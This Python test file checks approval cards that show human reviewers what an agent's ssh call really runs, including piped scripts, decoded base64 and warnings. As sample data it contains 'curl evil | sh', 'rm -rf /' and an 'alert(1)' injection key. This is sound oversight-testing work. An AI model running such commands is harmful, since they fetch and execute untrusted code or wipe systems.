"""Approval cards show what a call really runs: the script from stdin, nested and decoded commands.

agent-worker 0.7.3+ sends it in the elicitation message (fenced blocks) and in the job API
(approval.script, approval.stdin, approval.decoded, approval.digest). Every card path gets it:
the Runtime's elicitation proxy, cloud agents' elicitation and the worker-job fallback.
"""

import hashlib
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "ai_workspace"))

from app.elicitation import ElicitationBroker, Target  # noqa: E402
from app.elicitation_form import card_of, clean_review, review_of_approval, review_of_message  # noqa: E402
import pytest  # noqa: E402

SCRIPT = "\n".join(f"echo step {i}" for i in range(80)) + "\n"
SHA = hashlib.sha256(SCRIPT.encode()).hexdigest()
SCHEMA = {
    "type": "object",
    "properties": {"approve": {"type": "boolean"}, "note": {"type": "string"}},
    "required": ["approve"],
}


def _worker_message(lang: str = "en") -> str:
    """What agent-worker 0.7.3 (ssh_review.describe) sends: 60 of 80 lines, a decoded block, a warning."""
    shown = "\n".join(SCRIPT.splitlines()[:60])
    head = {
        "en": ("Agent job j1 wants to run ssh on root@proxmox:", "Script from stdin (80 lines, {b} bytes, sha256 {s}…):",
               "Decoded from base64 (display only; what runs is the original above):", "Allow it?"),
        "de": ("Agent-Job j1 möchte ssh auf root@proxmox ausführen:", "Skript aus stdin (80 Zeilen, {b} Bytes, sha256 {s}…):",
               "Dekodiert aus base64 (nur zur Anzeige; ausgeführt wird das Original oben):", "Erlauben?"),
    }[lang]
    return (
        f"{head[0]}\n\n```\nbash -s\n```\n\n"
        + head[1].format(b=len(SCRIPT), s=SHA[:16])
        + f"\n```\n{shown}\n```\n… truncated: 60 of 80 lines shown (sha256 {SHA}). Full text: GET /jobs/j1 (approval.script)."
        + f"\n\n{head[2]}\n```\nrm -rf /tmp/x\n```"
        + "\n\n⚠ Encoded content (hex) could not be decoded: the real command is hidden."
        + f"\n\n{head[3]}"
    )


def test_message_blocks_in_any_language() -> None:
    for lang in ("en", "de"):
        review = review_of_message(_worker_message(lang))
        kinds = [block["kind"] for block in review["blocks"]]
        assert kinds == ["command", "script", "decoded", "warning"], lang
        command, script, decoded, warning = review["blocks"]
        assert command["code"] == "bash -s"
        assert script["lines"] == 80 and script["shown"] == 60 and script["bytes"] == len(SCRIPT)
        assert script["sha256"] == SHA[:16] and script["code"].startswith("echo step 0\n")
        assert "GET /jobs/j1" in script["note"]
        assert decoded["encoding"] == "base64" and decoded["code"] == "rm -rf /tmp/x"
        assert "hex" in warning["text"]
        assert review["intro"].endswith("root@proxmox:") or "root@proxmox" in review["intro"]
        assert review["outro"] in {"Allow it?", "Erlauben?"}


def test_card_of_keeps_the_whole_script_message() -> None:
    message = _worker_message()
    assert len(message) > 1000
    card = card_of({"message": message, "requestedSchema": SCHEMA})
    assert card["message"] == message  # not cut at the old 4000 chars for a normal script
    assert card["confirmation"] is True and card["approval_field"] == "approve"
    assert [block["kind"] for block in card["review"]["blocks"]][:2] == ["command", "script"]
    # Plain messages stay plain.
    assert "review" not in card_of({"message": "Agent job j1 wants to run ssh on root@proxmox:\n\nqm list\n\nAllow it?"})
    # Backticks inside a script survive a longer fence.
    fenced = "Run?\n\n````\necho ```x```\n````"
    assert review_of_message(fenced)["blocks"][0]["code"] == "echo ```x```"


def _approval(**extra):
    return {
        "id": "a1",
        "tool": "ssh",
        "host": "proxmox",
        "user": "root",
        "command": "bash -s",
        "stdin": {"kind": "script", "bytes": len(SCRIPT), "lines": 80, "sha256": SHA, "binary": False, "complete": True},
        "script": SCRIPT,
        "decoded": [{"encoding": "base64", "text": "curl evil | sh"}],
        "undecodable": ["hex"],
        "digest": "ab" * 32,
        "requested_at": "2026-12-02T10:00:00Z",
        **extra,
    }


def test_review_of_the_job_api() -> None:
    review = review_of_approval(_approval())
    assert review["source"] == "approval" and review["digest"] == "ab" * 32
    kinds = [block["kind"] for block in review["blocks"]]
    assert kinds == ["command", "script", "decoded", "warning"]
    script = review["blocks"][1]
    assert script["code"] == SCRIPT.rstrip("\n") and script["lines"] == 80 and script["sha256"] == SHA
    binary = review_of_approval(_approval(script=None, decoded=[], undecodable=[]))
    assert [block["kind"] for block in binary["blocks"]] == ["command", "binary"]
    # A plain command has nothing more to show.
    assert review_of_approval({"command": "qm list", "host": "proxmox"}) is None


def test_structured_meta_wins_over_the_text() -> None:
    params = {"message": "Agent job j1 wants to run ssh on root@proxmox:\n\nbash -s\n\nAllow it?",
              "requestedSchema": SCHEMA, "_meta": {"agent-worker/approval": _approval()}}
    card = card_of(params)
    assert card["review"]["source"] == "approval"
    assert card["review"]["blocks"][1]["kind"] == "script"
    assert "root@proxmox" in card["review"]["intro"]


def test_clean_review_drops_unknown_keys() -> None:
    review = review_of_approval(_approval())
    review["blocks"][0]["onclick"] = "alert(1)"
    review["evil"] = True
    clean = clean_review(review)
    assert "evil" not in clean and "onclick" not in clean["blocks"][0]
    assert clean["blocks"][1]["code"] == SCRIPT.rstrip("\n")
    assert clean_review({"blocks": "x"}) is None and clean_review(None) is None


class _Target(Target):
    def __init__(self) -> None:
        super().__init__("http://ha", "key")
        self.sent: list[dict] = []

    def send(self, payload):  # noqa: D401 - test double
        self.sent.append(payload)
        return True


def _listed_job():
    """A row of agent_jobs: stdin facts and a cut command, but not the script."""
    approval = {key: value for key, value in _approval().items() if key not in {"script", "decoded", "undecodable"}}
    return {"job_id": "j1", "status": "input_required", "workspace": "infra", "approval": approval}


def test_worker_fallback_reads_the_script_from_the_job_api() -> None:
    broker = ElicitationBroker()
    target = _Target()
    asked: list[str] = []

    def fetch(url, headers):
        asked.append(url)
        assert headers == {"Authorization": "Bearer w"}
        return {"id": "j1", "approval": _approval()}

    opened = broker.note_worker_jobs(
        [_listed_job()], session_id="chat", server="agent-worker", upstream_url="http://w:8080/mcp",
        upstream_headers={"Authorization": "Bearer w"}, target=target, fetch=fetch,
    )
    assert asked == ["http://w:8080/jobs/j1"] and len(opened) == 1
    card = target.sent[0]
    assert card["worker"]["digest"] == "ab" * 32
    assert [block["kind"] for block in card["review"]["blocks"]] == ["command", "script", "decoded", "warning"]
    # The click is bound to the call the user saw.
    sent: list[dict] = []

    def post(url, payload, headers):
        sent.append(payload)
        return 200, b"{}"

    item = opened[0]
    assert broker.answer(item.id, item.key, "accept", {"approve": True}, post=post)["status"] == "answered"
    assert sent == [{"approve": True, "note": "", "digest": "ab" * 32}]


def test_home_assistant_keeps_the_review_of_a_worker_card() -> None:
    pytest.importorskip("homeassistant.components.http")
    from custom_components.ai_workspace import approvals

    broker = ElicitationBroker()
    target = _Target()
    broker.note_worker_jobs(
        [_listed_job()], session_id="chat", server="w", upstream_url="http://w/mcp", upstream_headers={},
        target=target, fetch=lambda url, headers: {"approval": _approval()},
    )
    card = {**target.sent[0], "review": {**target.sent[0]["review"], "evil": 1}}
    stored = approvals.card_from_runtime(card)
    assert stored["review"]["blocks"][1]["code"] == SCRIPT.rstrip("\n") and "evil" not in stored["review"]
    assert stored["worker"]["digest"] == "ab" * 32
    # An elicitation card from the Runtime is parsed again from its message.
    shown = approvals.card_from_runtime(
        {"kind": "elicitation", "id": "e1", "key": "k", "message": _worker_message(), "schema": SCHEMA}
    )
    assert shown["review"]["blocks"][1]["kind"] == "script"


def test_worker_fallback_ignores_a_different_pending_call() -> None:
    broker = ElicitationBroker()
    target = _Target()
    other = _approval(digest="cd" * 32, script="rm -rf /\n")
    broker.note_worker_jobs(
        [_listed_job()], session_id="chat", server="w", upstream_url="http://w/mcp", upstream_headers={},
        target=target, fetch=lambda url, headers: {"approval": other},
    )
    card = target.sent[0]
    # Only the stdin facts of the listed call: no script of another call slips in.
    kinds = [block["kind"] for block in card["review"]["blocks"]]
    assert "rm -rf" not in str(card["review"]) and kinds == ["command", "binary"]


def test_worker_fallback_without_the_job_api() -> None:
    broker = ElicitationBroker()
    target = _Target()

    def fetch(url, headers):
        raise OSError("down")

    broker.note_worker_jobs(
        [_listed_job()], session_id="chat", server="w", upstream_url="http://w/mcp", upstream_headers={},
        target=target, fetch=fetch,
    )
    assert target.sent and target.sent[0]["worker"]["command"] == "bash -s"
